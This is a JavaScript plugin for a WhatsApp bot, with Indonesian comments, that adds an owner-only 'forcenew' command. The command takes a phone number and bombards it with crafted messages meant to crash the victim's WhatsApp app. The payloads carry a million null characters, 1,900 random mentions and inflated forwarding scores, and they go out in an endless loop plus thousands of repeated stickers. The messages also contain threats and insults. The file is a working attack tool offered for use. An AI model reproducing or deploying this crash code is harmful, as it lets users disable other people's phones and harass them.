import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== DEPS =====
var _baileys = await import('@whiskeysockets/baileys');
var generateWAMessageFromContent = _baileys.generateWAMessageFromContent;

var _chalkMod = await import('chalk');
var chalk = _chalkMod.default || _chalkMod;

var sleep = function(ms) { return new Promise(function(r) { setTimeout(r, ms); }); };

// ===== FUNGSI 1: ONEMSG V2 (Infinite Loop) =====
async function ForcloseOneMSGV2(conn, target) {
  try {
    var msg1 = {
      extendedTextMessage: {
        text: "🩸 Ş€ŦŦØ Ø₣₣ƗĆƗΔŁ?\\nŴΔŇŦ ŦØ ҜƗŁŁ ¥ØỮ",
        contextInfo: {
          participant: target,
          stanzaId: conn.user.id,
          mentionedJid: ["13135550002@s.whatsapp.net"],
          forwardingScore: 98279,
          isForwarded: true
        }
      }
    };

    await conn.relayMessage(target, msg1, {
      participant: { jid: target },
      messageId: conn.generateMessageTag()
    });

    var loop = 0;
    while (true) {
      var msg2 = {
        stickerMessage: {
          url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
          fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
          fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
          mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
          mimetype: "image/webp",
          directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
          fileLength: "10610",
          mediaKeyTimestamp: "1775044724",
          isAnimated: false,
          stickerSentTs: "1775178503000",
          isAvatar: false,
          isAiSticker: false,
          isLottie: false
        }
      };

      var generate = await generateWAMessageFromContent(target, msg2, {});
      
      await conn.relayMessage(target, {
        groupStatusMessageV2: {
          message: generate.message
        }
      }, {
        participant: { jid: target },
        messageId: conn.generateMessageTag()
      });
      
      await sleep(970);
      
      var msg3 = {
        interactiveResponseMessage: {
          body: {
            text: "Yatim Idiot",
            format: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "cta_call",
            paramsJson: "\\u0000".repeat(1000000),
            version: 3
          },
          contextInfo: {
            mentionedJid: [
              "0@s.whatsapp.net",
              "13135550002@s.whatsapp.net",
              ...Array.from({ length: 1900 }, function() {
                return '1' + Math.floor(Math.random() * 5000000000) + '@s.whatsapp.net';
              })
            ],
            forwardingScore: 98279,
            isForwarded: true,
            participant: target,
            remoteJid: target
          }
        }
      };
      
      var generate3 = await generateWAMessageFromContent(target, msg3, {});
      
      await conn.relayMessage(target, {
        groupStatusMessageV2: {
          message: generate3.message
        }
      }, {
        participant: { jid: target },
        messageId: conn.generateMessageTag()
      });
      
      loop++;
      console.log('CrashOneMessage sent to ' + target);
    }
  } catch (err) {
    console.error(err);
  }
}

// ===== FUNGSI 2: CURSED FC (1000 Loop) =====
async function xCursedFC(conn, jid) {
  for (var i = 0; i < 1000; i++) {
    await conn.relayMessage(jid, {
      groupStatusMessageV2: {
        message: {
          stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
            fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
            mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
            mimetype: "image/webp",
            directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
            fileLength: "10610",
            mediaKeyTimestamp: 1775044724,
            stickerSentTs: "1775044724091"
          }
        }
      }
    }, {
      messageId: null,
      participant: {
        jid: jid
      }
    });
    await sleep(1500);
  }
}

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {
case 'forcenew': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }
  
  if (!q) {
    await Reply('— contoh: ' + prefix + command + ' 62');
    return true;
  }
  
  var jidx = String(q).replace(/[^0-9]/g, "");
  if (jidx.startsWith('0')) {
    await Reply('— contoh: ' + prefix + command + ' 62 !!');
    return true;
  }
  
  var target = jidx + '@s.whatsapp.net';
  await Reply('success! send bug to ' + target + '\\n\\nᴛᴏʟᴏɴɢ ᴊᴇᴅᴀ 5ᴍᴇɴɪᴛ sᴇᴛᴇʟᴀʜ ɴɢᴇʙᴜɢ');
  
  // LOOPING EKSEKUSI
  for (var i = 0; i < 50; i++) {
    await ForcloseOneMSGV2(conn, target);
    await xCursedFC(conn, target); 
    await sleep(200);
  }
  
  try { console.log(chalk.red.bold("Success!")); } catch (e) { console.log("Success!"); }
  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:forcenew',
  commands: ['forcenew'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});